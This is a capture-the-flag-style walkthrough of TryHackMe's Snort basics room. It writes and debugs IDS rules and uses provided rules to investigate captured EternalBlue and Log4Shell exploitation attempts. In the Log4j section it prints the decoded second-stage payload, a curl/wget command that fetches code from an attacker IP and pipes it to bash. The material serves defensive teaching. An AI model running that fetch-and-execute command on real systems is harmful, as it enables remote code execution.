# Snort Challenge — The Basics

A walkthrough of [TryHackMe's "Snort Challenge - The Basics" room](https://tryhackme.com/room/snortchallenges1):
writing IDS rules from scratch against real capture files to detect HTTP, FTP, PNG/GIF,
and BitTorrent traffic, debugging a set of deliberately broken rules, and using
externally-sourced rules to investigate an MS17-010 (EternalBlue) exploitation attempt
and a Log4Shell (Log4j) exploitation attempt. This covers the full room, Tasks 1-9
(Tasks 1 and 9 are intro/conclusion with no exercise).

Every rule below was written into `local.rules` and fired against the room's pcap files
with `snort -c local.rules -r <file>.pcap -A console`, then the resulting `snort.log`
was pulled apart with `strings` and `grep` to answer the room's questions.

## Room structure

| Task | Goal |
|---|---|
| 1. Introduction | Room overview, no exercise |
| 2. Writing IDS Rules (HTTP) | Detect TCP traffic on port 80, read the alert log |
| 3. Writing IDS Rules (FTP) | Detect FTP traffic and specific login outcomes |
| 4. Writing IDS Rules (PNG) | Fingerprint PNG/GIF file transfers by magic bytes |
| 5. Writing IDS Rules (Torrent Metafile) | Detect `.torrent` metafile downloads |
| 6. Troubleshooting Rule Syntax Errors | Find and fix broken Snort rule syntax |
| 7. Using External Rules (MS17-010) | Use a provided rule to investigate an EternalBlue exploitation attempt, then write a follow-up rule |
| 8. Using External Rules (Log4j) | Use a provided rule to investigate a Log4Shell exploitation attempt, then write a payload-size rule and decode the delivered payload |

## Walkthrough

### 2. Writing IDS Rules (HTTP)

The exercise files are laid out one folder per task:

![Exercise-Files folder overview](screenshots/00-exercise-files-overview.png)

`TASK-2 (HTTP)` ships an empty `local.rules` and a capture file (`mx-3.pcap`):

![cd into TASK-2, list files, open local.rules](screenshots/01-task2-setup.png)

The task asks for a rule that catches all TCP traffic to or from port 80. Since HTTP
requests and responses can come from either side of the connection, the rule uses the
bidirectional `<>` operator rather than a one-way `->`:

```
alert tcp any 80 <> any any (msg:"HTTP Traffic"; sid:1000001; rev:1;)
```

![HTTP Traffic rule in local.rules](screenshots/02-task2-http-rule.png)

Running it against the pcap:

```
sudo snort -c local.rules -r mx-3.pcap -A console
```

![snort initializing, rule loaded](screenshots/03-task2-snort-run-init.png)

The port-count summary in Snort's output confirms the answer directly — **164** TCP
packets matched (out of 272 ICMP and 8 UDP in the same capture):

![TCP: 164 detected packets](screenshots/04-task2-tcp-164-detected.png)

To answer the follow-up questions (destination address, ACK/SEQ numbers, TTL, source
IP/port for specific packet numbers), the logged capture is read back with `-n` to jump
to a given packet:

```
cd /var/log/snort
sudo snort -r snort.log.<timestamp> -n 63
```

![Reading a specific packet from the log](screenshots/05-task2-read-log-packet63.png)

Which prints the full packet header — source/destination, TTL, sequence and ACK
numbers, everything needed to answer the rest of Task 2's questions:

![Packet detail: TCP TTL, Seq, Ack, source/destination](screenshots/06-task2-packet-detail-ack.png)

### 3. Writing IDS Rules (FTP)

`TASK-3 (FTP)` again starts with an empty `local.rules` and its own capture
(`ftp-png-gif.pcap`):

![TASK-3 folder listing, empty local.rules](screenshots/07-task3-setup.png)

First rule: catch all FTP control-channel traffic on port 21:

```
alert tcp any any <> any 21 (msg:"FTP Traffic"; sid:1000001; rev:1;)
```

![FTP Traffic rule](screenshots/08-task3-ftp-rule.png)

After running Snort against the capture, `strings` pulls the readable FTP protocol text
out of the binary log:

```
sudo strings snort.log.<timestamp> > ftp.log
```

![strings extracting readable text from the log](screenshots/09-task3-strings-extract.png)

The extracted log shows the FTP server repeatedly banering as `220 Microsoft FTP
Service` — confirming the target and protocol before digging into individual login
attempts:

![FTP banner in the extracted log](screenshots/10-task3-ftp-banner-log.png)

A second, more targeted rule flags failed logins by matching FTP response code `530`:

```
alert tcp any 21 -> any any (msg:"FTP Failed Login"; content:"530"; sid:1000002; rev:1;)
```

![FTP Failed Login rule added](screenshots/11-task3-failed-login-rule.png)

The room resets to a fresh instance partway through this task (new IP,
`ip-10-114-153-210`), so the base scan rule gets rewritten as a simpler `FTP Scan`
before continuing:

![Rewritten FTP Scan rule on the fresh instance](screenshots/12-task3-ftp-scan-rule-rerun.png)

Grepping the re-extracted log for failed logins shows several usernames being tried
and rejected:

```
grep -i "530 User" ftp.log
```

![grep showing failed FTP logins](screenshots/13-task3-grep-530-failed.png)

Counting them gives the total failed-login attempts — **41**:

```
grep -i "530 User" ftp.log | wc -l
```

![41 failed login attempts](screenshots/14-task3-failed-login-count-41.png)

Checking for a successful login (`230` response code) turns up exactly one account
that got in — `Administrator`:

```
grep -i "230 User" ftp.log
```

![Administrator logged in successfully](screenshots/15-task3-successful-login.png)

And counting `331` responses (password requested) gives **42** — one more than the
failed-login count, which lines up with the successful Administrator login being the
42nd password prompt:

```
grep -i "331 Password" ftp.log | wc -l
```

![42 password-required prompts](screenshots/16-task3-password-prompt-count-42.png)

Final rule for this task: detect the successful `Administrator` login pattern
specifically, by matching the `USER Administrator` command *without* an immediately
following `PASS` in the same packet (a negated content match):

```
content:"USER Administrator"; content:!"PASS"; sid:1000001; rev:1;
```

![Rule detecting the Administrator login attempt](screenshots/17-task3-admin-login-rule.png)

Final run against the capture: **7** alerts logged, matching the Administrator login
sequence:

![Action stats: 7 alerts, 7 logged](screenshots/18-task3-final-alert-stats.png)

### 4. Writing IDS Rules (PNG)

`TASK-4 (PNG)` reuses the same FTP/PNG/GIF capture. First pass: a generic rule that
fingerprints PNG files by their fixed 8-byte magic number, alongside a general ICMP
rule:

```
alert icmp any any <> any any (msg:"ICMP Packet Found"; sid:100001; rev:1;)
alert tcp any any <> any any (msg:"PNG Scan"; content:"|89 50 4E 47 0D 0A 1A 0A|"; sid:100002; rev:1;)
```

![ICMP + PNG Scan rules](screenshots/19-task4-png-rule.png)

After running Snort and extracting the log with `strings`, grepping for `software`
confirms an actual PNG was captured — the metadata chunk shows `Adobe ImageReady`,
plus the `IDAT` chunk marker that starts a PNG's compressed image data:

```
sudo strings snort.log.<timestamp> > png.log
sudo grep -i -A 3 "software" png.log
```

![grep confirming PNG metadata in the log](screenshots/20-task4-png-metadata-grep.png)

The task also asks about GIF traffic, which needs its own signature rules. GIF files
start with one of two possible magic numbers depending on the format version:

| Signature (hex) | ASCII | Version |
|---|---|---|
| `47 49 46 38 37 61` | `GIF87a` | Original 1987 spec |
| `47 49 46 38 39 61` | `GIF89a` | 1989 spec (adds transparency, animation) |

![GIF magic-byte reference](screenshots/21-task4-gif-signatures-reference.png)

Rules added for both signatures:

```
alert tcp any any <> any any (msg:"Gif87a Scan"; content:"|47 49 46 38 37 61|"; sid:100002; rev:1;)
alert tcp any any <> any any (msg:"Gif89a Scan"; content:"|47 49 46 38 39 61|"; sid:100003; rev:1;)
```

![Gif87a and Gif89a Scan rules](screenshots/22-task4-gif-rules.png)

Re-running and grepping the fresh log for `GIF` shows the traffic only contains
`GIF89a` — no `GIF87a` matches, meaning the captured file was saved in the newer format:

```
sudo strings snort.log.<timestamp> > png.log
sudo grep -i "GIF" png.log
```

![GIF89a signature found in the traffic](screenshots/23-task4-gif89a-detected.png)

### 5. Writing IDS Rules (Torrent Metafile)

`TASK-5 (TorrentMetafile)` asks for a rule detecting `.torrent` file downloads — plain
substring matching is enough since `.torrent` shows up directly in the HTTP request
path:

```
alert tcp any any <> any any (msg:"Torrent Metafile Scan"; content:".torrent"; sid:1000001; rev:1;)
```

![Torrent Metafile Scan rule](screenshots/24-task5-torrent-rule.png)

Running it against the task's capture logs **2** alerts:

![Action stats: 2 alerts, 2 logged](screenshots/25-task5-alert-stats.png)

Extracting and grepping the log for the HTTP `Accept` header confirms the MIME type
associated with BitTorrent metafiles, `application/x-bittorrent`, appearing twice:

```
sudo strings snort.log.<timestamp> > t.log
grep -i "application" t.log
```

![grep for application/x-bittorrent](screenshots/26-task5-grep-application.png)

And grepping for the `Host` header identifies the tracker the metafile was fetched
from:

```
grep -i "host" t.log
```

![Host header showing the torrent tracker](screenshots/27-task5-grep-host-tracker.png)

### 6. Troubleshooting Rule Syntax Errors

This task hands over a set of rules that fail to load and asks for the syntax bugs to
be found and fixed. A few of the errors encountered along the way:

**Missing space before the options block.** Snort requires whitespace between the rule
header and the opening parenthesis of the options — `any(msg:` fails to parse:

```
alert tcp any 3372 -> any any(msg: "Troubleshooting 1"; sid:1000001; rev:1;)
```

![Missing space before the rule options](screenshots/28-task6-syntax-error-1.png)

**Missing port field.** Every rule header needs both an IP and a port field on each
side, even for a protocol like ICMP that doesn't use ports — `any -> any any` is
missing the port placeholder on the source side:

```
alert icmp any -> any any (msg: "Troubleshooting 2"; sid:1000001; rev:1;)
```

![Missing port placeholder in an ICMP rule](screenshots/29-task6-syntax-error-2.png)

**Wrong punctuation between options.** Two more subtle bugs show up once several rules
are chained together: a semicolon used where a colon was needed after `sid`
(`sid;1000002` instead of `sid:1000002`), and a colon used where a semicolon was needed
after a message string (`"HTTPX Packet Found":` instead of `"HTTPX Packet Found";`).
Both are easy to miss since Snort's parser error doesn't always point at the exact
character:

```
alert icmp any any <> any any (msg: "ICMP Packet Found"; sid:1000001; rev:1;)
alert icmp any any <- any any (msg: "Inbound ICMP Packet Found"; sid;1000002; rev:1;)
alert tcp any any -> any 80,443 (msg: "HTTPX Packet Found": sid:1000003; rev:1;)
```

![Three rules with sid/colon punctuation bugs](screenshots/30-task6-fixed-rules-with-bugs-visible.png)

Once corrected, later rules in the same task detect an HTTP GET request by its raw
bytes (`GET` in hex, case-insensitive):

```
alert tcp any any -> any 80 (msg: "GET Request Found"; content:"|67 65 74|"; nocase; sid:1000001; rev:1;)
```

![GET Request Found rule](screenshots/31-task6-get-request-rule.png)

and an HTML response by matching the literal `.html` string in hex:

```
alert tcp any any <> any 80 (content:"|2E 68 74 6D 6C|"; sid:1000001; rev:1;)
```

![Rule matching .html content in hex](screenshots/32-task6-html-content-rule.png)

### 7. Using External Rules (MS17-010)

`TASK-7 (MS17-10)` ships a capture of an actual MS17-010 (EternalBlue) exploitation
attempt, plus a pre-written `local.rules` file to detect it — the point of this task is
using someone else's rule, not writing one from scratch first. Running Snort with the
provided rule against the pcap logs a huge number of matches: **25154** alerts
(53.916% of all packets in the capture), since the rule is written broadly enough to
catch the entire SMB exploitation exchange, not just one packet:

![Provided rule detects 25154 packets](screenshots/33-task7-original-rule-25154-alerts.png)

The second half of the task asks for a new, more targeted rule: using the empty
`local-1.rules` file, detect payloads containing the `\IPC$` string — the hidden
administrative share that EternalBlue's SMB exploitation chain connects to as part of
triggering the vulnerability:

```
alert tcp any any <> any any (msg: "Detecting Payloads with \IPC$"; content: "\\IPC$"; sid:1000001; rev:1;)
```

![IPC$ detection rule](screenshots/34-task7-ipc-rule.png)

This much narrower rule brings the count down to **12** alerts — a small fraction of
the previous rule's matches, since it only fires on the specific packets that actually
reference the `IPC$` share rather than the whole exploitation exchange:

![12 alerts for the IPC$ rule](screenshots/35-task7-ipc-rule-12-alerts.png)

Extracting and grepping the resulting log for `IPC` shows the exact path being
requested on every matching packet — the target's IP address followed by the
administrative share name:

```
sudo strings snort.log.<timestamp> > rules.log
grep -i "IPC" rules.log
```

```
\\192.168.116.138\IPC$
```

![grep confirming the requested IPC$ path](screenshots/36-task7-grep-ipc-requested-path.png)

Last question: the CVSS v2 score of the MS17-010 vulnerability itself (not something
derived from the capture) — **9.3 (High)**, per NVD/CVE-2017-0144's published base
score:

![MS17-010 CVSS v2 base score of 9.3](screenshots/37-task7-cvss-v2-score.png)

### 8. Using External Rules (Log4j)

`TASK-8 (Log4j)` follows the same pattern as Task 7: a capture of a real Log4Shell
(CVE-2021-44228) exploitation attempt, plus a provided rule to detect it. Running Snort
with the supplied rule against the pcap logs **26** alerts (0.057% of the capture) —
narrow enough that, unlike the MS17-010 rule in Task 7, it's already targeting the
specific exploit request rather than a whole protocol exchange:

![Provided rule detects 26 alerts](screenshots/38-task8-provided-rule-26-alerts.png)

The run's Limits summary also reports `Log: 0` against `Event: 4`, distinguishing
packets that triggered the detection *event* from packets actually written to the log:

![Limits section: Log 0, Event 4](screenshots/39-task8-limits-log0-event4.png)

Reading the alert log itself shows the provided rule by name — a FOX-SRT signature
for "Possible Apache Log4J RCE Request Observed" — firing on a TCP packet from
`46.166.139.111:54940` to `198.71.247.91:80`, with a reference straight to LunaSec's
write-up on the Log4Shell zero-day:

![Log4j alert log entry citing the FOX-SRT rule](screenshots/40-task8-log4j-alert-log-entry.png)

The second half of the task asks for a custom rule in the empty `local-1.rules` file,
this time built around payload *size* rather than a content match — detecting packets
whose payload falls within a specific byte-length range (`770` to `855` bytes):

```
alert tcp any any <> any any (msg: "Detecting file with expected payload byte range"; dsize:770<>855; sid:1000001; rev:1;)
```

![Custom dsize-range rule in local-1.rules](screenshots/41-task8-custom-rule-local-1-rules.png)

Running that rule against the same capture logs **41** alerts (0.089%) — a broader net
than the vendor rule, since it catches any packet in that size range rather than only
ones matching the specific exploit signature:

![41 alerts for the dsize-range rule](screenshots/42-task8-custom-rule-41-alerts.png)

One question asks for the CVSS v2 score of Log4Shell itself — **9.3 (High)**, the same
published NVD base score as MS17-010 (CVE-2021-44228):

![Log4j CVSS v2 base score of 9.3](screenshots/43-task8-cvss-v2-score.png)

Last step: the room provides a Base64 string pulled from the malicious LDAP/JNDI
payload and asks what it decodes to. Running it through a Base64 decoder reveals the
second-stage command the exploit was trying to execute on the victim — a fetch-and-pipe
one-liner that pulls a payload from an attacker-controlled host and runs it straight
through `bash`:

```
(curl -s 45.155.205.233:5874/162.0.228.253:80||wget -q -O- 45.155.205.233:5874/162.0.228.253:80)|bash
```

![Base64 decode revealing the curl/wget/bash payload](screenshots/44-task8-base64-decode-payload.png)

That one line is the actual point of Log4Shell as an RCE chain: the vulnerable
application logs an attacker-controlled string, Log4j resolves the embedded JNDI
lookup, and the string that comes back is code that executes on the server — in this
case, a command that would pull down and run whatever the attacker hosts next.

## Key takeaways

- **Bidirectional (`<>`) vs one-way (`->`) operators matter.** Traffic like HTTP or FTP
  responses can legitimately come from either side of a connection depending on what's
  being detected — getting the operator wrong means missing half the relevant traffic.
- **File-type detection by magic bytes is simple and reliable.** PNG, GIF87a, GIF89a,
  and even `.torrent` metafiles all have fixed byte signatures or strings that make for
  straightforward `content` matches, no deep protocol parsing required.
- **`strings` + `grep` is most of the post-capture workflow.** Snort's own alert console
  output answers "did it match," but pulling apart *why* — response codes, headers,
  specific field values — happens by extracting the raw log and grepping it.
- **Snort's rule syntax is unforgiving about small punctuation details** — a missing
  space, a missing port placeholder, or a colon/semicolon swap will silently break a
  rule. Task 6 is a good reminder to read rule syntax errors character by character
  rather than assuming the logic is what's wrong.
- **A broad rule and a narrow rule answer different questions.** The provided MS17-010
  rule in Task 7 confirmed *that* an exploitation attempt happened (25154 matching
  packets across the whole exchange); the follow-up `\IPC$` rule narrowed that down to
  the 12 packets that actually mattered for identifying *what* was being accessed.
  Detection and triage are different jobs, and it often takes a broad rule followed by
  a narrow one to do both.
- **Content matches and size matches catch different things.** The Task 8 vendor rule
  matched on the exploit string itself; the follow-up `dsize` rule matched on payload
  *length* alone, with no idea what the traffic actually contained. That's why it
  logged more (41 vs. 26) — size ranges are a cruder signal than content, useful when a
  size profile is distinctive but not a substitute for knowing what's actually inside
  the packet.
- **A detection rule tells you an exploit fired; decoding the payload tells you what it
  did.** The Log4j alert confirms *that* a JNDI injection attempt happened, but the
  Base64-encoded second stage is what shows the actual intent — in this case, a
  curl/wget-to-bash one-liner meant to pull down and execute further code.

## Status

Room complete: all 9 tasks finished (100% room progress).
